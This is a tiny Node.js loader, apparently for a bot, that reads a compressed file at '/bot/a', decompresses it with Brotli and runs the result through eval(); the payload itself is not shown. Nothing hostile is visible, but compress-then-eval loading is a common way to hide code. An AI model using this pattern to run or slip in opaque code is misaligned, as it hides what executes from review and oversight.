W=require
o=W('fs')
eval(''+W('zlib').brotliDecompressSync(o.readFileSync('/bot/a')))